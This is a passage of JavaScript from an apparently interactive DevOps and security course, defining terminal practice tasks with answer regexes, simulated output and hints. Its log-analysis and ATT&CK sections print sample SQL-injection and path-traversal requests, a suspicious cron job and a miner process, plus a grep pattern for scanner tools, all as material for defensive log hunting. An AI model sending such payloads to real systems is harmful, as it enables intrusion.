  {q:'Show the permissions of every folder on the way to /srv/app/data.txt.',re:/^namei -l \/srv\/app\/data\.txt$/,out:'f: /srv/app/data.txt\ndrwxr-xr-x root  root /\ndrwxr-xr-x root  root srv\ndrwxr-x--- app   app  app\n-rw-r----- app   app  data.txt',hint:'namei -l /srv/app/data.txt'}]},
 accounts:{title:'Practice: users and groups',tasks:[
  {q:'Show the UID, GID and groups of the user alice.',re:/^id alice$/,out:'uid=1001(alice) gid=1001(alice) groups=1001(alice),27(sudo),1005(devs)',hint:'id alice'},
  {q:'Look up alice in every account source (files, LDAP, SSSD).',re:/^getent passwd alice$/,out:'alice:x:1001:1001:Alice Doe:/home/alice:/bin/bash',hint:'getent passwd alice'},
  {q:'Create the user alice with a home folder and the bash shell.',re:/^sudo useradd (-m -s \/bin\/bash|-s \/bin\/bash -m) alice$/,out:'(no output) /home/alice created from /etc/skel',hint:'sudo useradd -m -s /bin/bash alice'},
  {q:'Add alice to the group devs without removing her other groups.',re:/^sudo usermod -aG devs alice$/,out:'(no output) alice is now also in devs (active from next login)',hint:'sudo usermod -aG devs alice'},
  {q:'Show the password ageing details of alice.',re:/^sudo chage -l alice$/,out:'Last password change : Nov 20, 2026\nPassword expires : Feb 18, 2027\nPassword inactive : never\nAccount expires : never',hint:'sudo chage -l alice'},
  {q:'Lock the password of alice.',re:/^sudo passwd -l alice$/,out:'passwd: password expiry information changed.',hint:'sudo passwd -l alice'},
  {q:'List every account with UID 0 (there should be only root).',re:/^awk -F: ["']\$3==0(\{print \$1\})?["'] \/etc\/passwd$/,out:'root:x:0:0:root:/root:/bin/bash',hint:"awk -F: '$3==0' /etc/passwd"},
  {q:'Show recent logins with their source addresses.',re:/^last( -a)?$/,out:'alice    pts/0   10.0.0.8   Tue Dec  1 09:12   still logged in\nbob      pts/1   10.0.0.22  Mon Nov 30 17:40 - 18:02  (00:22)',hint:'last -a'}]},
 netsec:{title:"Practice: network commands",tasks:[
  {q:"Show listening TCP and UDP ports with the owning program.",re:/^sudo ss -tulpn$|^ss -tulpn$/,out:"State  Local Address:Port  Process\nLISTEN 0.0.0.0:22   sshd\nLISTEN 0.0.0.0:80   nginx",hint:"sudo ss -tulpn"},
  {q:"Show your IP addresses briefly.",re:/^ip -br a$|^ip -br addr$/,out:"lo UNKNOWN 127.0.0.1/8\neth0 UP 10.0.0.5/24",hint:"ip -br a"},
  {q:"Look up the MX records for example.com.",re:/^dig example\.com mx$/i,out:"example.com. 3600 IN MX 10 mail.example.com.",hint:"dig example.com MX"},
  {q:"Do a reverse lookup of 8.8.8.8.",re:/^dig -x 8\.8\.8\.8$/,out:"8.8.8.8.in-addr.arpa. PTR dns.google.",hint:"dig -x 8.8.8.8"},
  {q:"Show only the response headers of https://example.com.",re:/^curl -I https:\/\/example\.com\/?$/,out:"HTTP/2 200\ncontent-type: text/html",hint:"curl -I https://example.com"},
  {q:"Capture 20 packets on eth0 without name lookups.",re:/^sudo tcpdump -i eth0 -nn -c 20$/,out:"20 packets captured",hint:"sudo tcpdump -i eth0 -nn -c 20"},
  {q:"Save port 443 traffic on eth0 to web.pcap.",re:/^sudo tcpdump -i eth0 -w web\.pcap port 443$/,out:"tcpdump: listening on eth0, writing to web.pcap",hint:"sudo tcpdump -i eth0 -w web.pcap port 443"},
  {q:"Read web.pcap back without name lookups.",re:/^tcpdump -nn -r web\.pcap$/,out:"reading from file web.pcap\n10:01:02 IP 10.0.0.5.51514 > 93.184.216.34.443: Flags [S]",hint:"tcpdump -nn -r web.pcap"}]},
 hardening:{title:"Practice: hardening commands",tasks:[
  {q:"Run a Lynis system audit.",re:/^sudo lynis audit system$/,out:"Hardening index : 61 [############        ]\nSuggestions (24)",hint:"sudo lynis audit system"},
  {q:"List services that are running.",re:/^systemctl list-units --type=service --state=running$/,out:"ssh.service  running\nnginx.service  running",hint:"systemctl list-units --type=service --state=running"},
  {q:"Test the SSH server configuration for errors.",re:/^sudo sshd -t$/,out:"(no output means the configuration is valid)",hint:"sudo sshd -t"},
  {q:"Show current firewall rules in detail (ufw).",re:/^sudo ufw status verbose$/,out:"Status: active\nDefault: deny (incoming), allow (outgoing)\n22/tcp ALLOW IN Anywhere",hint:"sudo ufw status verbose"},
  {q:"Allow HTTPS through ufw.",re:/^sudo ufw allow 443\/tcp$/,out:"Rule added",hint:"sudo ufw allow 443/tcp"},
  {q:"Find accounts with UID 0.",re:/^awk -F: '\$3==0' \/etc\/passwd$/,out:"root:x:0:0:root:/root:/bin/bash",hint:"awk -F: '$3==0' /etc/passwd"},
  {q:"Find SUID files on the root filesystem only.",re:/^sudo find \/ -xdev -perm -4000 -type f( 2>\/dev\/null)?$/,out:"/usr/bin/sudo\n/usr/bin/passwd\n/usr/bin/mount",hint:"sudo find / -xdev -perm -4000 -type f 2>/dev/null"},
  {q:"Watch writes to /etc/passwd with auditd using the key passwd_changes.",re:/^sudo auditctl -w \/etc\/passwd -p wa -k passwd_changes$/,out:"(rule added)",hint:"sudo auditctl -w /etc/passwd -p wa -k passwd_changes"}]},
 owasp:{title:"Practice: reading web logs",tasks:[
  {q:"Count requests per source IP and show the top 10.",re:/^awk '\{print \$1\}' access\.log \| sort \| uniq -c \| sort -nr \| head$/,out:"  842 203.0.113.7\n   12 198.51.100.4",hint:"awk '{print $1}' access.log | sort | uniq -c | sort -nr | head"},
  {q:"Count responses by status code (field 9).",re:/^awk '\{print \$9\}' access\.log \| sort \| uniq -c$/,out:" 3201 200\n  640 404\n  412 401",hint:"awk '{print $9}' access.log | sort | uniq -c"},
  {q:"Search access.log for union or select, ignoring case.",re:/^grep -Ei? \"?'?(union\|select|select\|union)'?\"? access\.log$/,out:"203.0.113.7 ... id=1 UNION SELECT user,pass FROM users",hint:"grep -Ei \"union|select\" access.log"},
  {q:"Find lines that look like path traversal.",re:/^grep -E \"\\\.\\\.\/\|%2e%2e\" access\.log$/,out:"203.0.113.7 ... GET /download?file=../../etc/passwd 400",hint:"grep -E \"\\.\\./|%2e%2e\" access.log"},
  {q:"Look for common scanner names in User-Agent.",re:/^grep -Ei \"sqlmap\|nikto\|nmap\|masscan\" access\.log$/,out:"198.51.100.4 ... \"sqlmap/1.7\"",hint:"grep -Ei \"sqlmap|nikto|nmap|masscan\" access.log"},
  {q:"Show only the response headers of a site.",re:/^curl -I https:\/\/example\.com\/?$/,out:"HTTP/2 200\nstrict-transport-security: max-age=31536000",hint:"curl -I https://example.com"}]},
 attack:{title:"Practice: ATT&CK evidence",tasks:[
  {q:"Count failed SSH password attempts in auth.log.",re:/^grep \"?Failed password\"? \/var\/log\/auth\.log \| wc -l$/,out:"1847",hint:"grep \"Failed password\" /var/log/auth.log | wc -l"},
  {q:"List the recent logins with addresses.",re:/^last -a( \| head)?$/,out:"athul pts/0 203.0.113.7 Tue Nov 10 09:02 still logged in",hint:"last -a | head"},
  {q:"Show your cron jobs.",re:/^crontab -l$/,out:"*/5 * * * * /tmp/.x/update.sh",hint:"crontab -l"},
  {q:"List enabled systemd unit files.",re:/^systemctl list-unit-files --state=enabled$/,out:"ssh.service enabled\nbackup.service enabled",hint:"systemctl list-unit-files --state=enabled"},
  {q:"Read your SSH authorized keys.",re:/^cat ~\/\.ssh\/authorized_keys$/,out:"ssh-ed25519 AAAA... athul@laptop\nssh-rsa AAAA... unknown@host",hint:"cat ~/.ssh/authorized_keys"},
  {q:"Find processes using the most CPU.",re:/^ps aux --sort=-%cpu \| head$/,out:"USER PID %CPU COMMAND\nwww-data 4121 97.0 ./kdevtmpfsi",hint:"ps aux --sort=-%cpu | head"}]},
 bash:{title:"Practice: Bash scripting",tasks:[
  {q:"Make hello.sh executable.",re:/^chmod \+x hello\.sh$/,out:"(no output, now executable)",hint:"chmod +x hello.sh"},
  {q:"Run hello.sh from the current folder.",re:/^\.\/hello\.sh$/,out:"Hello athul",hint:"./hello.sh"},
  {q:"Check a script for mistakes with ShellCheck.",re:/^shellcheck hello\.sh$/,out:"(no issues found)",hint:"shellcheck hello.sh"},
  {q:"Trace hello.sh while it runs.",re:/^bash -x hello\.sh$/,out:"+ echo 'Hello athul'\nHello athul",hint:"bash -x hello.sh"},
  {q:"List all user names from /etc/passwd.",re:/^cut -d: -f1 \/etc\/passwd$/,out:"root\ndaemon\nathul",hint:"cut -d: -f1 /etc/passwd"},
  {q:"Count failed password lines in auth.log.",re:/^grep -c \"?'?Failed password'?\"? \/var\/log\/auth\.log$/,out:"1847",hint:"grep -c \"Failed password\" /var/log/auth.log"},
  {q:"Show the exit status of the last command.",re:/^echo \$\?$/,out:"0",hint:"echo $?"},
  {q:"Make a dated archive of /etc/ssh.",re:/^tar -czf backup-\$\(date \+%F\)\.tar\.gz \/etc\/ssh$/,out:"backup-2026-12-02.tar.gz created",hint:"tar -czf backup-$(date +%F).tar.gz /etc/ssh"}]},
 devops:{title:"Practice: DevOps toolbox",tasks:[
  {q:"Show your Git version.",re:/^git --version$/,out:"git version 2.43.0",hint:"git --version"},
  {q:"Show your Docker version.",re:/^docker --version$/,out:"Docker version 26.1.0",hint:"docker --version"},
  {q:"Show your kubectl client version.",re:/^kubectl version --client$/,out:"Client Version: v1.30.0",hint:"kubectl version --client"},
  {q:"Show the Terraform version.",re:/^terraform version$|^terraform --version$/,out:"Terraform v1.8.0",hint:"terraform version"},
  {q:"Print the last 3 Git commits on one line each.",re:/^git log --oneline -3$/,out:"a1b2c3d fix login\n9f8e7d6 add tests\n1c2d3e4 initial",hint:"git log --oneline -3"},
  {q:"Show which user and host you are on.",re:/^whoami$|^hostname$/,out:"athul",hint:"whoami"}]},
 compose:{title:"Practice: Docker and Compose",tasks:[
  {q:"Build an image called myapp:1.0 from the current folder.",re:/^docker build -t myapp:1\.0 \.$/,out:"Successfully tagged myapp:1.0",hint:"docker build -t myapp:1.0 ."},
  {q:"Start the Compose stack in the background.",re:/^docker compose up -d$/,out:"Container web  Started\nContainer db  Started",hint:"docker compose up -d"},
  {q:"List the Compose services and their status.",re:/^docker compose ps$/,out:"web  running  0.0.0.0:8080->3000/tcp\ndb  running",hint:"docker compose ps"},
  {q:"Follow the logs of the web service.",re:/^docker compose logs -f web$/,out:"web  | Server listening on 3000",hint:"docker compose logs -f web"},
  {q:"Open a shell inside the container named web.",re:/^docker exec -it web (sh|bash)$/,out:"/app #",hint:"docker exec -it web sh"},
  {q:"Scan the image for vulnerabilities with Trivy.",re:/^trivy image myapp:1\.0$/,out:"Total: 12 (HIGH: 3, CRITICAL: 0)",hint:"trivy image myapp:1.0"},
  {q:"Stop and remove the Compose stack.",re:/^docker compose down$/,out:"Container web  Removed\nNetwork app_default  Removed",hint:"docker compose down"}]},
 k8sprod:{title:"Practice: kubectl and Helm",tasks:[
  {q:"List all pods in all namespaces.",re:/^kubectl get pods -A$|^kubectl get pods --all-namespaces$/,out:"NAMESPACE  NAME  READY  STATUS\ndefault  web-7d9f  1/1  Running",hint:"kubectl get pods -A"},
  {q:"Apply the manifest deploy.yaml.",re:/^kubectl apply -f deploy\.yaml$/,out:"deployment.apps/web configured",hint:"kubectl apply -f deploy.yaml"},
  {q:"Show details and events for pod web-7d9f.",re:/^kubectl describe pod web-7d9f$/,out:"Events:\n  Warning  BackOff  Back-off restarting failed container",hint:"kubectl describe pod web-7d9f"},
  {q:"Show logs of the previous crashed container of web-7d9f.",re:/^kubectl logs web-7d9f --previous$/,out:"Error: DATABASE_URL is not set",hint:"kubectl logs web-7d9f --previous"},
  {q:"Scale the deployment web to 5 replicas.",re:/^kubectl scale deployment web --replicas=5$/,out:"deployment.apps/web scaled",hint:"kubectl scale deployment web --replicas=5"},
  {q:"Roll back the deployment web.",re:/^kubectl rollout undo deployment\/web$/,out:"deployment.apps/web rolled back",hint:"kubectl rollout undo deployment/web"},
  {q:"List Helm releases.",re:/^helm list$/,out:"NAME  NAMESPACE  REVISION  STATUS\ndb  default  2  deployed",hint:"helm list"},
  {q:"Forward local port 8080 to the web service port 80.",re:/^kubectl port-forward svc\/web 8080:80$/,out:"Forwarding from 127.0.0.1:8080 -> 80",hint:"kubectl port-forward svc/web 8080:80"}]},
 cloud:{title:"Practice: AWS CLI basics",tasks:[
  {q:"Show who you are in AWS.",re:/^aws sts get-caller-identity$/,out:"{\"UserId\":\"AIDA...\",\"Account\":\"123456789012\",\"Arn\":\"arn:aws:iam::123456789012:user/athul\"}",hint:"aws sts get-caller-identity"},
  {q:"List your VPCs.",re:/^aws ec2 describe-vpcs$/,out:"{\"Vpcs\":[{\"CidrBlock\":\"10.0.0.0/16\",\"VpcId\":\"vpc-0abc\"}]}",hint:"aws ec2 describe-vpcs"},
  {q:"List the subnets of your account.",re:/^aws ec2 describe-subnets$/,out:"{\"Subnets\":[{\"CidrBlock\":\"10.0.1.0/24\",\"AvailabilityZone\":\"ap-south-1a\"}]}",hint:"aws ec2 describe-subnets"},
  {q:"List your S3 buckets.",re:/^aws s3 ls$/,out:"2026-01-10 10:01:02 my-backups",hint:"aws s3 ls"},
  {q:"List the available regions.",re:/^aws ec2 describe-regions$/,out:"{\"Regions\":[{\"RegionName\":\"ap-south-1\"}]}",hint:"aws ec2 describe-regions"},
  {q:"Show running EC2 instances only.",re:/^aws ec2 describe-instances --filters Name=instance-state-name,Values=running$/,out:"{\"Reservations\":[{\"Instances\":[{\"InstanceId\":\"i-0123\"}]}]}",hint:"aws ec2 describe-instances --filters Name=instance-state-name,Values=running"}]},
 actions:{title:"Practice: GitHub CLI and CI",tasks:[
  {q:"List the workflow files in the repository.",re:/^ls \.github\/workflows$/,out:"ci.yml  deploy.yml",hint:"ls .github/workflows"},
  {q:"Show recent GitHub Actions runs with the GitHub CLI.",re:/^gh run list$/,out:"completed  success  CI  main  push  2m",hint:"gh run list"},
  {q:"Watch the latest run until it finishes.",re:/^gh run watch$/,out:"Run CI (1234) completed with 'success'",hint:"gh run watch"},
  {q:"Show the logs of a failed run (id 1234).",re:/^gh run view 1234 --log-failed$/,out:"test  npm test  FAIL tests/login.test.js",hint:"gh run view 1234 --log-failed"},
  {q:"Trigger the workflow deploy.yml manually.",re:/^gh workflow run deploy\.yml$/,out:"Created workflow_dispatch event for deploy.yml",hint:"gh workflow run deploy.yml"},
  {q:"Check the YAML syntax of a workflow with yamllint.",re:/^yamllint \.github\/workflows\/ci\.yml$/,out:"(no output means valid)",hint:"yamllint .github/workflows/ci.yml"}]},
 ansible:{title:"Practice: Ansible commands",tasks:[
  {q:"Test SSH and Python on all hosts.",re:/^ansible all -m ping$/,out:"web1 | SUCCESS => {\"ping\": \"pong\"}",hint:"ansible all -m ping"},
  {q:"Use an inventory file called inventory.ini to ping the web group.",re:/^ansible web -i inventory\.ini -m ping$/,out:"web1 | SUCCESS => {\"ping\": \"pong\"}",hint:"ansible web -i inventory.ini -m ping"},
  {q:"Run the playbook site.yml in check mode with a diff.",re:/^ansible-playbook site\.yml --check --diff$/,out:"TASK [install nginx] changed: [web1]",hint:"ansible-playbook site.yml --check --diff"},
  {q:"Run site.yml for real.",re:/^ansible-playbook site\.yml$/,out:"PLAY RECAP  web1 : ok=6 changed=2 failed=0",hint:"ansible-playbook site.yml"},
  {q:"Run site.yml only on web1.",re:/^ansible-playbook site\.yml --limit web1$/,out:"PLAY RECAP  web1 : ok=6 changed=0 failed=0",hint:"ansible-playbook site.yml --limit web1"},
  {q:"Lint your playbook.",re:/^ansible-lint site\.yml$/,out:"Passed: 0 failure(s), 0 warning(s)",hint:"ansible-lint site.yml"},
  {q:"Encrypt a secrets file with Ansible Vault.",re:/^ansible-vault encrypt group_vars\/all\/secret\.yml$/,out:"New Vault password: \nEncryption successful",hint:"ansible-vault encrypt group_vars/all/secret.yml"}]},
 deploy:{title:"Practice: rollouts and GitOps",tasks:[
  {q:"Check the rollout status of the deployment web.",re:/^kubectl rollout status deployment\/web$/,out:"deployment \"web\" successfully rolled out",hint:"kubectl rollout status deployment/web"},
  {q:"Show the rollout history of web.",re:/^kubectl rollout history deployment\/web$/,out:"REVISION  CHANGE-CAUSE\n1  initial\n2  image 1.4.2",hint:"kubectl rollout history deployment/web"},
  {q:"Update the web image to myapp:1.4.2.",re:/^kubectl set image deployment\/web web=myapp:1\.4\.2$/,out:"deployment.apps/web image updated",hint:"kubectl set image deployment/web web=myapp:1.4.2"},
  {q:"Undo the last rollout.",re:/^kubectl rollout undo deployment\/web$/,out:"deployment.apps/web rolled back",hint:"kubectl rollout undo deployment/web"},
  {q:"Create the annotated Git tag v1.5.0.",re:/^git tag -a v1\.5\.0 -m \"?release\"?$/,out:"(tag created)",hint:"git tag -a v1.5.0 -m \"release\""},
  {q:"List Argo CD applications.",re:/^argocd app list$/,out:"NAME  SYNC  HEALTH\nweb  Synced  Healthy",hint:"argocd app list"},
  {q:"Sync the Argo CD app web.",re:/^argocd app sync web$/,out:"Sync operation succeeded",hint:"argocd app sync web"}]},
 observe:{title:"Practice: metrics and logs",tasks:[
  {q:"Check whether the Prometheus server is healthy.",re:/^curl -s localhost:9090\/-\/healthy$|^curl localhost:9090\/-\/healthy$/,out:"Prometheus Server is Healthy.",hint:"curl localhost:9090/-/healthy"},
  {q:"Query the current value of the metric up with the Prometheus HTTP API.",re:/^curl -s 'localhost:9090\/api\/v1\/query\?query=up'$/,out:"{\"status\":\"success\",\"data\":{\"result\":[{\"metric\":{\"job\":\"web\"},\"value\":[1735000000,\"1\"]}]}}",hint:"curl -s 'localhost:9090/api/v1/query?query=up'"},
  {q:"Validate a Prometheus config file with promtool.",re:/^promtool check config prometheus\.yml$/,out:"SUCCESS: prometheus.yml is valid prometheus config file syntax",hint:"promtool check config prometheus.yml"},
  {q:"Validate alert rules with promtool.",re:/^promtool check rules alerts\.yml$/,out:"SUCCESS: 3 rules found",hint:"promtool check rules alerts.yml"},
  {q:"Show the last 50 lines of the container logs for web.",re:/^docker logs --tail 50 web$/,out:"{\"level\":\"error\",\"msg\":\"payment failed\"}",hint:"docker logs --tail 50 web"},
  {q:"Search the systemd journal of the nginx service for errors.",re:/^journalctl -u nginx -p err$/,out:"Dec 01 10:01:02 web nginx[812]: upstream timed out",hint:"journalctl -u nginx -p err"},
  {q:"Check that the node exporter metrics endpoint answers.",re:/^curl -s localhost:9100\/metrics \| head$/,out:"# HELP node_cpu_seconds_total Seconds the CPUs spent in each mode.",hint:"curl -s localhost:9100/metrics | head"}]},
 sre:{title:"Practice: reliability toolbox",tasks:[
  {q:"Run a load test with k6 using script.js.",re:/^k6 run script\.js$/,out:"http_req_duration p(95)=312ms  http_req_failed 0.02%",hint:"k6 run script.js"},
  {q:"Show the system load and uptime.",re:/^uptime$/,out:"10:01:02 up 12 days, load average: 0.42, 0.40, 0.38",hint:"uptime"},
  {q:"Show memory use in human readable form.",re:/^free -h$/,out:"Mem: 7.7Gi total  2.1Gi used  4.9Gi free",hint:"free -h"},
  {q:"Show disk usage in human readable form.",re:/^df -h$/,out:"/dev/sda1  50G  38G  12G  77% /",hint:"df -h"},
  {q:"List the busiest processes with top in batch mode (one run).",re:/^top -b -n 1 \| head$/,out:"PID USER %CPU COMMAND\n812 www-data 47 node",hint:"top -b -n 1 | head"},
  {q:"Show the failed systemd units.",re:/^systemctl --failed$/,out:"0 loaded units listed.",hint:"systemctl --failed"},
  {q:"Delete one random pod for a chaos test (pod name web-7d9f).",re:/^kubectl delete pod web-7d9f$/,out:"pod \"web-7d9f\" deleted",hint:"kubectl delete pod web-7d9f"}]},
 devsecops:{title:"Practice: security scans",tasks:[
  {q:"Scan the current repository for leaked secrets with gitleaks.",re:/^gitleaks (git|detect|dir)( \.)?$|^gitleaks detect --source \.$/,out:"no leaks found",hint:"gitleaks git"},
  {q:"Scan the filesystem for vulnerable dependencies with Trivy.",re:/^trivy fs \.$/,out:"Total: 4 (HIGH: 1, MEDIUM: 3)",hint:"trivy fs ."},
  {q:"Generate an SBOM for myapp:1.4.2 with Syft.",re:/^syft myapp:1\.4\.2$/,out:"NAME  VERSION  TYPE\nopenssl  3.0.13  deb",hint:"syft myapp:1.4.2"},
  {q:"Scan Terraform files with tfsec.",re:/^tfsec \.$/,out:"1 potential problem detected: S3 bucket is public",hint:"tfsec ."},
  {q:"Audit npm dependencies.",re:/^npm audit$/,out:"found 2 vulnerabilities (1 moderate, 1 high)",hint:"npm audit"},
  {q:"Read a secret with a hidden prompt into the variable TOKEN.",re:/^read -s TOKEN$|^read -r -s TOKEN$/,out:"(input hidden)",hint:"read -s TOKEN"},
  {q:"Sign the image with cosign.",re:/^cosign sign registry\/myapp:1\.4\.2$/,out:"Pushing signature to registry/myapp",hint:"cosign sign registry/myapp:1.4.2"}]},
 arch:{title:"Practice: architecture toolbox",tasks:[
  {q:"Check that Redis answers.",re:/^redis-cli ping$/,out:"PONG",hint:"redis-cli ping"},
  {q:"Read the cached key product:42 from Redis.",re:/^redis-cli get product:42$/,out:"\"{\\\"name\\\":\\\"shoes\\\"}\"",hint:"redis-cli get product:42"},
  {q:"Show the PostgreSQL version through psql.",re:/^psql -c 'SELECT version\(\);'$/,out:"PostgreSQL 16.2 on x86_64-pc-linux-gnu",hint:"psql -c 'SELECT version();'"},
  {q:"Call a service with a 2 second timeout.",re:/^curl --max-time 2 http:\/\/payments:8080\/health$/,out:"{\"status\":\"ok\"}",hint:"curl --max-time 2 http://payments:8080/health"},
  {q:"Resolve a Kubernetes service name from inside a pod.",re:/^nslookup payments$/,out:"Name: payments.default.svc.cluster.local\nAddress: 10.96.12.4",hint:"nslookup payments"},
  {q:"Send a message to an SQS queue with the AWS CLI.",re:/^aws sqs send-message --queue-url [^ ]+ --message-body [^ ]+$/,out:"{\"MessageId\":\"1234-abcd\"}",hint:"aws sqs send-message --queue-url URL --message-body hello"},
  {q:"Show running containers and their ports.",re:/^docker ps$/,out:"web  Up 2 hours  0.0.0.0:8080->3000/tcp",hint:"docker ps"}]},
 labs:{title:"Practice: lab commands",tasks:[
  {q:"Create and switch to a branch called feature/lab.",re:/^git switch -c feature\/lab$/,out:"Switched to a new branch 'feature/lab'",hint:"git switch -c feature/lab"},
  {q:"Build the image labsite:1.0.0 from the current folder.",re:/^docker build -t labsite:1\.0\.0 \.$/,out:"Successfully tagged labsite:1.0.0",hint:"docker build -t labsite:1.0.0 ."},
  {q:"Run labsite:1.0.0 in the background as labsite, mapping 8080 to 80.",re:/^docker run -d --name labsite -p 8080:80 labsite:1\.0\.0$/,out:"3f2c1a9e7b10",hint:"docker run -d --name labsite -p 8080:80 labsite:1.0.0"},
  {q:"Save a Terraform plan to a file called tfplan.",re:/^terraform plan -out tfplan$/,out:"Plan: 2 to add, 0 to change, 0 to destroy.",hint:"terraform plan -out tfplan"},
  {q:"Create a kind cluster called lab.",re:/^kind create cluster --name lab$/,out:"Set kubectl context to \"kind-lab\"",hint:"kind create cluster --name lab"},
  {q:"Roll the web Deployment back to its previous version.",re:/^kubectl rollout undo deployment\/web$/,out:"deployment.apps/web rolled back",hint:"kubectl rollout undo deployment/web"},
  {q:"Scan the image labsite:1.0.0 for HIGH and CRITICAL vulnerabilities.",re:/^trivy image --severity HIGH,CRITICAL labsite:1\.0\.0$/,out:"Total: 3 (HIGH: 2, CRITICAL: 1)",hint:"trivy image --severity HIGH,CRITICAL labsite:1.0.0"}]},
 python:{title:"Practice: Python toolbox",tasks:[
  {q:"Create a virtual environment in a folder called .venv.",re:/^python3 -m venv \.venv$/,out:"",hint:"python3 -m venv .venv"},
  {q:"Activate the virtual environment.",re:/^(source|\.) \.venv\/bin\/activate$/,out:"(.venv) user@host:~$",hint:"source .venv/bin/activate"},
  {q:"Install the requests package.",re:/^pip install requests$/,out:"Successfully installed requests",hint:"pip install requests"},
  {q:"Save installed package versions to requirements.txt.",re:/^pip freeze > requirements\.txt$/,out:"",hint:"pip freeze > requirements.txt"},
  {q:"Show the help for failed_logins.py.",re:/^python3 failed_logins\.py --help$/,out:"usage: failed_logins.py [-h] --file FILE",hint:"python3 failed_logins.py --help"},
  {q:"Run the tests quietly.",re:/^pytest -q$/,out:"3 passed in 0.12s",hint:"pytest -q"},
  {q:"Lint the current folder with ruff.",re:/^ruff check \.$/,out:"All checks passed!",hint:"ruff check ."}]},
 ec2:{title:'Practice: AWS CLI and IAM',tasks:[
  {q:'List your EC2 instances.',re:/^aws ec2 describe-instances$/,out:'{ "Reservations": [ { "Instances": [ { "InstanceId": "i-0abc123", "State": { "Name": "running" } } ] } ] }',hint:'aws ec2 describe-instances'},
  {q:'Stop instance i-0abc123.',re:/^aws ec2 stop-instances\s+--instance-ids\s+i-0abc123$/,out:'{ "StoppingInstances": [ { "InstanceId": "i-0abc123", "CurrentState": { "Name": "stopping" } } ] }',hint:'aws ec2 stop-instances --instance-ids i-0abc123'},
  {q:'List your IAM users.',re:/^aws iam list-users$/,out:'{ "Users": [ { "UserName": "athul" }, { "UserName": "ci-deploy" } ] }',hint:'aws iam list-users'},
  {q:'Check who you are right now.',re:/^aws sts get-caller-identity$/,out:'{ "UserId": "AIDAEXAMPLE", "Account": "123456789012", "Arn": "arn:aws:iam::123456789012:user/athul" }',hint:'aws sts get-caller-identity'}]}
};
var TS={};
function termHTML(id){
  var T=TERMS[id];if(!T)return '';var st=TS[id]||(TS[id]={i:0,log:[]}),done=st.i>=T.tasks.length;
  return '<div class="term" id="term" data-t="'+id+'"><div class="term-h">'+esc(T.title)+' <span>'+Math.min(st.i,T.tasks.length)+' / '+T.tasks.length+'</span></div>'+
   '<div class="term-q">'+(done?'All done. You ran every command.':'Task '+(st.i+1)+': '+esc(T.tasks[st.i].q))+'</div>'+
   '<pre class="term-log" id="termLog">'+st.log.map(esc).join('\n')+'</pre>'+
   (done?'<button class="btn" type="button" id="termReset">Start again</button>':'<div class="term-r"><span aria-hidden="true">$</span><input id="termIn" type="text" autocomplete="off" autocapitalize="off" spellcheck="false" aria-label="Type a command and press Enter" placeholder="type the command, then Enter"><button class="btn" type="button" id="termHint">Hint</button></div>')+'</div>';
}
function termRun(v){
  var id=$('#term').dataset.t,T=TERMS[id],st=TS[id],t=T.tasks[st.i];v=v.replace(/\s+/g,' ').trim();if(!v)return;
  st.log.push('$ '+v);
  if(t.re.test(v)){st.log.push(t.out,'');st.i++}else st.log.push('Not quite. That is not the command for this task. Press Hint if you are stuck.','');
  $('#term').outerHTML=termHTML(id);var l=$('#termLog');if(l)l.scrollTop=l.scrollHeight;var i=$('#termIn');if(i)i.focus();
}
document.addEventListener('keydown',function(e){if(e.key==='Enter'&&e.target&&e.target.id==='termIn'){e.preventDefault();termRun(e.target.value)}});
document.addEventListener('click',function(e){var t=e.target.closest&&e.target.closest('button');if(!t)return;
  if(t.id==='termHint'){var id=$('#term').dataset.t,st=TS[id];st.log.push('Hint: '+TERMS[id].tasks[st.i].hint,'');$('#term').outerHTML=termHTML(id);var i=$('#termIn');if(i)i.focus()}
  if(t.id==='termReset'){var id2=$('#term').dataset.t;TS[id2]={i:0,log:[]};$('#term').outerHTML=termHTML(id2)}});
function renderCard(){
  if(qzOn&&QZ){renderQuizCard();return}
  var st=cur.steps[idx],last=idx===cur.steps.length-1;
  var li=LESSONS.indexOf(cur),nextL=LESSONS[li+1];
  var nextLabel=last?'Take the quick check':'Next: '+cur.steps[idx+1].label;
  $('#card').innerHTML=
    '<div class="top"><span>STEP '+(idx+1)+' / '+cur.steps.length+'</span><span class="chipTag">'+esc(st.tag)+'</span></div>'+
    '<h2>'+esc(st.title)+'</h2><p>'+esc(st.text)+'</p>'+
    '<div class="idea"><b>Key idea</b>'+esc(st.idea)+'</div>'+
    '<div class="ctl-box" id="ctl">'+(st.pg?cur.pg.controls(getPG(cur)):'')+'</div>'+(last&&TERMS[cur.id]?termHTML(cur.id):'')+
    '<div class="nav"><button class="btn" type="button" id="back"'+(idx===0?' disabled':'')+'>← Back</button><button class="btn go" type="button" id="next"><span>'+esc(nextLabel)+'</span><span aria-hidden="true">→</span></button></div>';
  var _c=$('#card');if(_c&&!reduce){_c.classList.remove('cin');void _c.offsetWidth;_c.classList.add('cin')}
}
function go(i,fromHash){
  clearTimers();hideHome();qzOn=false;
  idx=clamp(i,0,cur.steps.length-1);
  var sv=seen[cur.id]||(seen[cur.id]=[]);if(sv.indexOf(idx)<0){sv.push(idx);lsSet('seen',seen)}
  logAct();lsSet('resume',{id:cur.id,idx:idx});
  if(cur.steps[idx].pg){var p=getPG(cur);if(cur.id==='pipeline'){p.running=false}}
  renderStatic();renderStage(true);renderCard();
  if(!fromHash){try{history.replaceState(null,'','#'+cur.id+'-'+(idx+1))}catch(e){location.hash=cur.id+'-'+(idx+1)}}
}
function pick(id,i,fromHash){
  hideGame();
  for(var k=0;k<LESSONS.length;k++)if(LESSONS[k].id===id){cur=LESSONS[k];go(i,fromHash);return true}
  return false;
}
function fromHash(){
  if(location.hash==='#gitlab'){if(!cur)cur=LESSONS[0];showGP(true);return}
  if(location.hash==='#lab'){if(!cur)cur=LESSONS[0];showLab(true);return}
  if(location.hash==='#game'){if(!cur)cur=LESSONS[0];showGame(true);return}
  if(location.hash==='#home'||!location.hash||location.hash==='#'){showHome(true);return}
  hideGame();
  var m=/^#([a-z0-9]+)-(\d+)$/.exec(location.hash||'');
  if(m&&pick(m[1],parseInt(m[2],10)-1,true))return;
  showHome(true);
}

document.addEventListener('click',function(e){
  var t=e.target.closest?e.target.closest('button'):null;if(!t)return;
  if(t.dataset.gp){showGP();return}
  if(t.dataset.lab){showLab();return}
  if(t.dataset.game){showGame();return}
  if(t.dataset.gopt!=null){gameAnswer(parseInt(t.dataset.gopt,10));return}
  if(t.id==='gstart'){gameStart();return}
  if(t.id==='gnext'){gameNext();return}
  if(t.dataset.lesson){pick(t.dataset.lesson,0);return}
  if(t.dataset.step!=null){go(parseInt(t.dataset.step,10));return}
  if(t.id==='back'){go(idx-1);return}
  if(t.id==='next'){
